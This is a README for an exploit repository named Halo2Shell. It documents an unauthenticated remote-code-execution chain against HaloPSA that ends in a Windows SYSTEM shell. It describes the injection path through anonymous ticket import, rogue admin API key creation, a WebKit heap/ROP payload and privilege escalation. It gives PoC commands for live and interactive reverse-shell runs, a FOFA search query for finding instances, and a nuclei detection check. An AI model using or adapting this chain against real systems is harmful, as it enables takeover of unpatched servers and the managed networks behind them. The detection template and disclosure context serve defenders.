# Halo2Shell

Unauthenticated remote-code-execution chain for HaloPSA 2.250.112 / database 2250 on Windows/IIS that ends in an `NT AUTHORITY\SYSTEM` shell.

Original research and PoC by Sean Bales (MSPNightmare): https://github.com/MSPNightmare/CVEs/tree/HEAD/0-Days/Halo/Halo2Shell
The PoC files in this repository are identical to the original section. The original README is kept as `README.original.md`.
No CVE is assigned. Halo took its hosted platform offline after the publication; self-hosted installs had no patch at disclosure.

## Mini analysis

The chain runs without a login:

1. Anonymous `POST /api/Tickets` with `_importtype=slack` bypasses the anonymous-access gate. A crafted `extra_actions` `new_asset` entry puts attacker SQL in a field `sqllookup`, which the server executes as the IIS app-pool database login. `/api/kbarticle/vote` was a second entry point reported by the vendor.
2. The SQL creates a time-bounded Administrator API application (`HALOPSA-OP-*`) with a known key and can reset the linked Administrator password.
3. With the admin API key, files are staged through the email attachment store and an `EmailTemplate` preview is triggered. The preview is rendered by the bundled `wkhtmltoimage.exe` (0.12.5), which runs the crafted WebKit payload and starts `cmd.exe` / PowerShell.
4. The app pool holds `SeImpersonatePrivilege`; the helper exploits `McpManagementService` to raise the shell to `NT AUTHORITY\SYSTEM`.

The build is checked first with the unauthenticated `GET /api/InstanceInfo?include_mobile_info=true` endpoint.

## FOFA dork

FOFA query, replace your-domain.com with your organisation domain:

```text
domain="your-domain.com" && (title="Halo" || body="HaloPSA")
```

This is a FOFA dork. FOFA indexes the HaloPSA login page (title "Halo", portal `/portal/`), not the API path. Validate every hit with the nuclei template or `./poc.sh --check`; FOFA hits are candidates, not proof.

## Nuclei template

`halo2shell-halopsa-instanceinfo.yaml` requests `GET /api/InstanceInfo?include_mobile_info=true` and matches the validated build 2.250.112 / database 2250.

```bash
nuclei -t halo2shell-halopsa-instanceinfo.yaml -u https://halopsa.example.com
```

## How to use the PoC

Requirements: Python 3.10+ with `requests`, bash, direct network access to an authorized HaloPSA target, and a callback port reachable from the target. The helper `bin/ObjrefSystemHelper.exe` is built from `src/ObjrefSystemHelper.cs` with Mono `mcs` (`./build.sh`).

```bash
./poc.sh --target https://halopsa.example.com --dry-run      # plan, zero requests
./poc.sh --target https://halopsa.example.com --check        # read-only GET /api/InstanceInfo
./poc.sh --target https://halopsa.example.com                # live chain, self-cleaning
./poc.sh --target https://halopsa.example.com --interactive  # SYSTEM shell prompt
```

Common options:

| Option | Purpose |
| --- | --- |
| `--check` | local checks plus one read-only `GET /api/InstanceInfo` |
| `--dry-run` | print the plan without target requests |
| `--callback-host HOST`, `--tcp-port PORT` | reverse shell callback (default auto, 4444) |
| `--no-print-admin-key --no-retain-admin-key` | self-cleaning run without printing the temporary key |
| `--no-reset-admin-password` | leave the Administrator password unchanged |
| `--web-root PATH`, `--static-prefix PREFIX` | layout overrides (default `C:\Halo\WebApp\api`, `/api/Attachments/SentItems/`) |
| `--revoke-app-id UUID` | revoke a retained `HALOPSA-OP-*` API application |

The live run prints status JSON and writes evidence under `evidence/runs/`. Use it only on systems you own or have explicit authorization to test.

## Package layout

```text
poc.sh                         Entry point
reproduce.py                   Exploit runner and fixture management
reverse_listener.py            One-shot automated proof listener
interactive_listener.py        Interactive SYSTEM shell listener
build.sh                       Helper compiler driver
build_final_exploit.py         wkhtmltoimage payload builder
build_command_exploit.py       Command-line payload wrapper
exploit_final_template.js      WebKit 534 UAF/heap/ROP payload
src/ObjrefSystemHelper.cs      COM SYSTEM-elevation helper source
halo2shell-halopsa-instanceinfo.yaml  Nuclei detection template
README.original.md             Original README from MSPNightmare/CVEs
```

## Sources

- Huntress: https://www.huntress.com/blog/halo2shell-halopsa
- The Hacker News: https://thehackernews.com/2026/12/halo-takes-its-entire-hosted-psa.html
- Field Effect: https://fieldeffect.com/blog/halo2shell-could-compromise-windows-servers
- Original PoC: https://github.com/MSPNightmare/CVEs/tree/HEAD/0-Days/Halo/Halo2Shell
